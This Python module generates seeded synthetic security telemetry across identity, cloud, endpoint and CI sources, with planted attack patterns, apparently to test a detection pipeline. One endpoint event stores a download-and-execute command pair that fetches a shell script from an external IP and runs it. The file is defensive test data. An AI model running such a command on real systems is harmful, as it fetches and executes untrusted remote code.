"""Synthetic security telemetry generators (seeded, deterministic).

Four sources, mirroring what a detection team collects:
- identity: login / MFA events (CloudTrail-style)
- cloud: AWS-style audit events (IAM changes, key creation)
- endpoint: process execution / sensor events
- build: CI build-pipeline events (artifact downloads, secret access)

Every event carries a stable event_id so the pipeline can dedupe and
lineage can be traced back to the raw row.
"""
from __future__ import annotations

import random

BASE_TS = 1_769_800_000  # fixed epoch so runs are reproducible


def _ev(event_id, ts, source, actor, asset, action, outcome, ip, country, asn, details=None):
    return {
        "event_id": event_id,
        "ts": ts,
        "source": source,
        "actor": actor,
        "asset": asset,
        "action": action,
        "outcome": outcome,
        "ip": ip,
        "country": country,
        "asn": asn,
        "details": details or {},
    }


def identity_events(rng: random.Random) -> list[dict]:
    """Login / MFA events, including two planted attack patterns."""
    events = []
    actors = ["alice.chen", "bob.okafor", "carol.diaz", "dave.kim"]
    countries = ["US", "US", "US", "GB"]
    asns = ["AS12345", "AS12345", "AS67890", "AS12345"]
    for i, actor in enumerate(actors):
        for j in range(6):
            events.append(_ev(
                f"idn-{i}-{j}", BASE_TS + j * 3600, "identity", actor,
                "idp", "login", "success", f"203.0.113.{10 + i}",
                countries[i], asns[i],
                {"mfa": "push", "method": "sso"},
            ))
    # Planted: failed-login burst for alice.chen (6 failures in 8 minutes).
    for j in range(6):
        events.append(_ev(
            f"idn-burst-{j}", BASE_TS + 50_000 + j * 80, "identity",
            "alice.chen", "idp", "login", "failure", "198.51.100.77",
            "RU", "AS99999", {"mfa": "none", "method": "password"},
        ))
    # Planted: impossible travel for carol.diaz — US login, then BR 20 min later.
    events.append(_ev(
        "idn-travel-1", BASE_TS + 60_000, "identity", "carol.diaz",
        "idp", "login", "success", "203.0.113.12", "US", "AS67890",
        {"mfa": "push", "method": "sso"},
    ))
    events.append(_ev(
        "idn-travel-2", BASE_TS + 61_200, "identity", "carol.diaz",
        "idp", "login", "success", "189.60.44.10", "BR", "AS54321",
        {"mfa": "push", "method": "sso"},
    ))
    # Planted: MFA failure then success within 5 minutes (push-phishing shape).
    events.append(_ev(
        "idn-mfa-fail", BASE_TS + 70_000, "identity", "bob.okafor",
        "idp", "login", "failure", "203.0.113.11", "US", "AS12345",
        {"mfa": "push_denied", "method": "sso"},
    ))
    events.append(_ev(
        "idn-mfa-ok", BASE_TS + 70_240, "identity", "bob.okafor",
        "idp", "login", "success", "203.0.113.11", "US", "AS12345",
        {"mfa": "push", "method": "sso"},
    ))
    # Planted: login from an ASN never seen for dave.kim.
    events.append(_ev(
        "idn-new-asn", BASE_TS + 80_000, "identity", "dave.kim",
        "idp", "login", "success", "45.90.12.8", "NL", "AS77777",
        {"mfa": "push", "method": "sso"},
    ))
    rng.shuffle(events)
    return events


def cloud_events(rng: random.Random) -> list[dict]:
    """AWS-style audit events, including a planted privilege escalation."""
    events = [
        _ev("cld-1", BASE_TS + 1000, "cloud", "deploy-bot", "aws:iam",
            "AssumeRole", "success", "10.0.0.5", "US", "AS12345",
            {"role": "arn:aws:iam::123:role/deployer"}),
        _ev("cld-2", BASE_TS + 2000, "cloud", "alice.chen", "aws:s3",
            "GetObject", "success", "10.0.0.6", "US", "AS12345",
            {"bucket": "build-artifacts"}),
        # Planted: non-admin actor attaches an admin policy to themselves.
        _ev("cld-3", BASE_TS + 90_000, "cloud", "carol.diaz", "aws:iam",
            "AttachUserPolicy", "success", "189.60.44.10", "BR", "AS54321",
            {"policy_arn": "arn:aws:iam::aws:policy/AdministratorAccess"}),
        _ev("cld-4", BASE_TS + 90_100, "cloud", "carol.diaz", "aws:iam",
            "CreateAccessKey", "success", "189.60.44.10", "BR", "AS54321",
            {"user": "carol.diaz"}),
        # Benign: an admin attaches a policy (must NOT fire the rule).
        _ev("cld-5", BASE_TS + 95_000, "cloud", "sec-admin", "aws:iam",
            "AttachUserPolicy", "success", "10.0.0.5", "US", "AS12345",
            {"policy_arn": "arn:aws:iam::aws:policy/ReadOnlyAccess"}),
    ]
    rng.shuffle(events)
    return events


def endpoint_events(rng: random.Random) -> list[dict]:
    """Endpoint sensor events, including a planted suspicious process chain."""
    events = [
        _ev("end-1", BASE_TS + 3000, "endpoint", "alice.chen", "host-014",
            "process_exec", "success", "10.0.1.14", "US", "AS12345",
            {"command": "git pull origin main", "pid": 4102}),
        _ev("end-2", BASE_TS + 4000, "endpoint", "bob.okafor", "host-022",
            "process_exec", "success", "10.0.1.22", "US", "AS12345",
            {"command": "npm run build", "pid": 8810}),
        # Planted: curl to an external host, then chmod +x — download-and-execute shape.
        _ev("end-3", BASE_TS + 100_000, "endpoint", "dave.kim", "host-031",
            "process_exec", "success", "10.0.1.31", "US", "AS12345",
            {"command": "curl -s http://45.90.12.8/payload.sh -o /tmp/x.sh", "pid": 5520}),
        _ev("end-4", BASE_TS + 100_030, "endpoint", "dave.kim", "host-031",
            "process_exec", "success", "10.0.1.31", "US", "AS12345",
            {"command": "chmod +x /tmp/x.sh && /tmp/x.sh", "pid": 5521}),
    ]
    rng.shuffle(events)
    return events


def build_events(rng: random.Random) -> list[dict]:
    """CI build-pipeline events, including a planted artifact exfiltration."""
    events = [
        _ev("bld-1", BASE_TS + 5000, "build", "deploy-bot", "ci-runner-3",
            "build_start", "success", "10.0.2.3", "US", "AS12345",
            {"repo": "web-app", "commit": "a1b2c3d"}),
        _ev("bld-2", BASE_TS + 6000, "build", "deploy-bot", "ci-runner-3",
            "artifact_upload", "success", "10.0.2.3", "US", "AS12345",
            {"artifact": "web-app-1.4.2.tgz"}),
        # Planted: artifact download from an external IP, not a runner.
        _ev("bld-3", BASE_TS + 110_000, "build", "carol.diaz", "ci-runner-3",
            "artifact_download", "success", "189.60.44.10", "BR", "AS54321",
            {"artifact": "web-app-1.4.2.tgz"}),
        # Planted: secret access from the build job by a human actor.
        _ev("bld-4", BASE_TS + 110_100, "build", "carol.diaz", "ci-runner-3",
            "secret_access", "success", "189.60.44.10", "BR", "AS54321",
            {"secret": "prod-deploy-key"}),
    ]
    rng.shuffle(events)
    return events


def generate_all(seed: int = 42) -> list[dict]:
    """All synthetic telemetry, in one list."""
    rng = random.Random(seed)
    return (
        identity_events(rng)
        + cloud_events(rng)
        + endpoint_events(rng)
        + build_events(rng)
    )
